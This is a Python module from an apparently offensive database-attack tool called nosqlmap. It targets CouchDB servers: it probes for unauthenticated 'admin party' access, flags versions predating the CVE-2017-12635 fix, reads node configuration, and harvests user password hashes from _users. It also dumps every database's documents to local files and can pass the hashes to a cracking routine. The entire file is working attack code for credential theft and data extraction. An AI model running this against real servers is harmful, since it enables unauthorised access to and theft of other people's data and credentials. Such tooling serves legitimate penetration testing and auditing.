"""Direct CouchDB attacks over HTTP: unauth/admin-party checks, enumeration, dump, CVE-2017-12635 check."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
from rich.table import Table

from nosqlmap import output
from nosqlmap.db import crack as crackmod

# CVE-2017-12635 (JSON parser role injection) was fixed in 1.7.0 and 2.1.1.
CVE_2017_12635_FIXED = ((1, 7, 0), (2, 1, 1))


def _client(host: str, port: int, scheme: str, username: str | None,
            password: str | None, timeout: float, verify: bool) -> httpx.Client:
    auth = (username, password or "") if username else None
    return httpx.Client(base_url=f"{scheme}://{host}:{port}", auth=auth,
                        timeout=timeout, verify=verify, follow_redirects=False,
                        headers={"User-Agent": "nosqlmap"})


def _get(client: httpx.Client, path: str) -> httpx.Response | None:
    try:
        return client.get(path)
    except httpx.HTTPError as exc:
        output.debug(f"GET {path}: {exc}")
        return None


def _version_tuple(version: str | None) -> tuple[int, ...]:
    if not version:
        return ()
    nums = []
    for part in version.split(".")[:3]:
        digits = "".join(c for c in part if c.isdigit())
        if not digits:
            break
        nums.append(int(digits))
    return tuple(nums)


def cve_2017_12635_vulnerable(version: str | None) -> bool | None:
    """True if the version predates the fix. This is a version check only, never exploitation."""
    v = _version_tuple(version)
    if len(v) < 2:
        return None
    if v[0] >= 2:
        return v < CVE_2017_12635_FIXED[1]
    if v[0] == 1:
        return v < CVE_2017_12635_FIXED[0]
    return True  # 0.x


def check_access(host: str, port: int = 5984, scheme: str = "http",
                 username: str | None = None, password: str | None = None,
                 timeout: float = 5.0, verify: bool = False) -> dict[str, Any]:
    """Probe ``/``, detect admin-party (no admins configured), classify access."""
    result: dict[str, Any] = {"service": "couchdb", "host": host, "port": port,
                              "status": "unreachable", "version": None}
    with _client(host, port, scheme, username, password, timeout, verify) as client:
        root = _get(client, "/")
        if root is None:
            return result
        try:
            body = root.json()
        except ValueError:
            result["status"] = "error"
            result["detail"] = f"non-JSON root (HTTP {root.status_code})"
            return result
        if "couchdb" not in body and body.get("couchdb") != "Welcome":
            result["status"] = "error"
            result["detail"] = "does not look like CouchDB"
            return result
        result["version"] = body.get("version")
        result["features"] = body.get("features")
        result["vendor"] = (body.get("vendor") or {}).get("name")

        # Admin party: no admins configured -> anyone is admin.
        allusers = _get(client, "/_all_dbs")
        result["admin_party"] = False
        if allusers is not None and allusers.status_code == 200:
            result["status"] = "open"
            session = _get(client, "/_session")
            if session is not None and session.status_code == 200:
                roles = (session.json().get("userCtx") or {}).get("roles", [])
                if "_admin" in roles and not username:
                    result["admin_party"] = True
        elif allusers is not None and allusers.status_code in (401, 403):
            result["status"] = "auth_failed" if username else "auth_required"
        else:
            result["status"] = "error"
            result["detail"] = f"/_all_dbs HTTP {allusers.status_code if allusers else '?'}"
    result["cve_2017_12635_susceptible"] = cve_2017_12635_vulnerable(result["version"])
    return result


def list_dbs(client: httpx.Client) -> list[str]:
    r = _get(client, "/_all_dbs")
    if r is not None and r.status_code == 200:
        try:
            return r.json()
        except ValueError:
            pass
    return []


def db_info(client: httpx.Client, name: str) -> dict[str, Any]:
    r = _get(client, f"/{name}")
    if r is not None and r.status_code == 200:
        try:
            d = r.json()
            return {"name": name, "doc_count": d.get("doc_count"), "disk_size":
                    (d.get("sizes") or {}).get("file", d.get("disk_size"))}
        except ValueError:
            pass
    return {"name": name, "doc_count": None, "disk_size": None}


def read_config(client: httpx.Client) -> dict[str, Any] | None:
    """Try the node config endpoint (admin-only; leaks admin hashes, secret, bind address)."""
    for path in ("/_node/_local/_config", "/_config"):
        r = _get(client, path)
        if r is not None and r.status_code == 200:
            try:
                return {"path": path, "config": r.json()}
            except ValueError:
                continue
        if r is not None and r.status_code in (401, 403):
            output.debug(f"{path} requires admin")
    return None


def list_users(client: httpx.Client) -> list[dict[str, Any]]:
    """User docs and credential hashes from ``/_users/_all_docs?include_docs=true``."""
    r = _get(client, "/_users/_all_docs?include_docs=true")
    if r is None or r.status_code != 200:
        output.debug(f"/_users not readable (HTTP {r.status_code if r else '?'})")
        return []
    users = []
    try:
        rows = r.json().get("rows", [])
    except ValueError:
        return []
    for row in rows:
        doc = row.get("doc") or {}
        if not str(doc.get("_id", "")).startswith("org.couchdb.user:"):
            continue
        users.append({
            "name": doc.get("name"), "roles": doc.get("roles", []),
            "scheme": doc.get("password_scheme", "simple" if "password_sha" in doc else None),
            "hash": crackmod.record_from_couch_user(doc),
        })
    return users


def dump(client: httpx.Client, out_dir: str | Path, dbs: list[str] | None = None,
         limit: int | None = 1000) -> list[dict[str, Any]]:
    """Write each database's documents as a JSON array to ``out_dir/<db>.json``."""
    out = Path(out_dir)
    written = []
    targets = dbs or list_dbs(client)
    for name in targets:
        params = {"include_docs": "true"}
        if limit:
            params["limit"] = str(limit)
        r = _get(client, f"/{name}/_all_docs?" + "&".join(f"{k}={v}" for k, v in params.items()))
        if r is None or r.status_code != 200:
            output.warn(f"cannot read {name} (HTTP {r.status_code if r else '?'})")
            continue
        try:
            docs = [row["doc"] for row in r.json().get("rows", []) if row.get("doc")]
        except ValueError:
            continue
        out.mkdir(parents=True, exist_ok=True)
        path = out / f"{name.replace('/', '_')}.json"
        path.write_text(json.dumps(docs, indent=2, default=str), encoding="utf-8")
        written.append({"db": name, "documents": len(docs), "path": str(path)})
        output.debug(f"dumped {len(docs)} docs from {name} -> {path}")
    return written


def _print_info(access: dict[str, Any]) -> None:
    t = Table(title="CouchDB server", show_header=False)
    for k in ("version", "vendor", "status", "admin_party", "cve_2017_12635_susceptible", "features"):
        if access.get(k) is not None:
            t.add_row(k, str(access[k]))
    output.console.print(t)


def _print_dbs(dbs: list[dict[str, Any]]) -> None:
    t = Table(title="Databases")
    t.add_column("Database")
    t.add_column("Docs", justify="right")
    t.add_column("Size", justify="right")
    for d in dbs:
        t.add_row(d["name"], str(d["doc_count"]), str(d["disk_size"]))
    output.console.print(t)


def _print_users(users: list[dict[str, Any]]) -> None:
    t = Table(title="Users")
    for col in ("User", "Roles", "Scheme"):
        t.add_column(col)
    for u in users:
        t.add_row(str(u["name"]), ", ".join(u["roles"]), str(u["scheme"]))
    output.console.print(t)
    for u in users:
        h = u["hash"]
        if h:
            output.info(f"{u['name']} {h['type']} salt={h['salt']} "
                        f"{'i=' + str(h['iterations']) + ' ' if h['type'] == 'couch-pbkdf2' else ''}"
                        f"hash={h['hash']}")


def run(host: str, port: int = 5984, scheme: str = "http", username: str | None = None,
        password: str | None = None, timeout: float = 5.0, verify: bool = False,
        enum: bool = True, users: bool = True, config: bool = True,
        dump_dir: str | None = None, limit: int | None = 1000, dbs: list[str] | None = None,
        crack_hashes: bool = False, wordlist: str | None = None, charset: str | None = None,
        max_len: int | None = None, json_out: str | None = None) -> dict[str, Any]:
    """Run the selected CouchDB attacks and return a report dict."""
    report: dict[str, Any] = {"target": f"{host}:{port}"}
    output.info(f"checking CouchDB access on {scheme}://{host}:{port}")
    access = check_access(host, port, scheme, username, password, timeout, verify)
    report["access"] = access
    if access["status"] == "unreachable":
        output.error("cannot connect to CouchDB")
        return _finish(report, json_out)
    if access["status"] == "error":
        output.error(f"not usable: {access.get('detail')}")
        return _finish(report, json_out)
    if access["status"] == "auth_required":
        output.warn("CouchDB requires authentication; supply --db-user/--db-pass")
    elif access["status"] == "auth_failed":
        output.error("authentication failed")
        return _finish(report, json_out)
    else:
        how = "admin party (no admins configured!)" if access["admin_party"] else \
              (f"as '{username}'" if username else "unauthenticated")
        output.success(f"CouchDB {access.get('version') or '?'} accessible: {how}")
    if access.get("cve_2017_12635_susceptible"):
        output.warn(f"version {access['version']} predates the CVE-2017-12635 fix "
                    "(privilege escalation via _users role injection) -- check only, not exploited")
    _print_info(access)

    with _client(host, port, scheme, username, password, timeout, verify) as client:
        if enum:
            names = list_dbs(client)
            report["databases"] = [db_info(client, n) for n in names]
            if report["databases"]:
                _print_dbs(report["databases"])
        if config:
            cfg = read_config(client)
            if cfg:
                output.success(f"node config readable at {cfg['path']} (admin access)")
                report["config"] = cfg
        if users or crack_hashes:
            report["users"] = list_users(client)
            if report["users"]:
                _print_users(report["users"])
            else:
                output.warn("no _users docs / hashes readable")
        if dump_dir:
            report["dump"] = dump(client, dump_dir, dbs, limit)
            total = sum(x["documents"] for x in report["dump"])
            output.success(f"dumped {total} documents to {dump_dir}")
        if crack_hashes and report.get("users"):
            if not (wordlist or charset or max_len):
                output.warn("cracking needs a wordlist or a charset/max_len")
            else:
                records = [u["hash"] for u in report["users"] if u["hash"]]
                report["cracked"] = crackmod.run(records, wordlist, charset, max_len)
    return _finish(report, json_out)


def _finish(report: dict[str, Any], json_out: str | None) -> dict[str, Any]:
    if json_out:
        Path(json_out).parent.mkdir(parents=True, exist_ok=True)
        Path(json_out).write_text(json.dumps(report, indent=2, default=str), encoding="utf-8")
        output.info(f"report written to {json_out}")
    return report


__all__ = ["check_access", "cve_2017_12635_vulnerable", "list_dbs", "db_info",
           "read_config", "list_users", "dump", "run"]
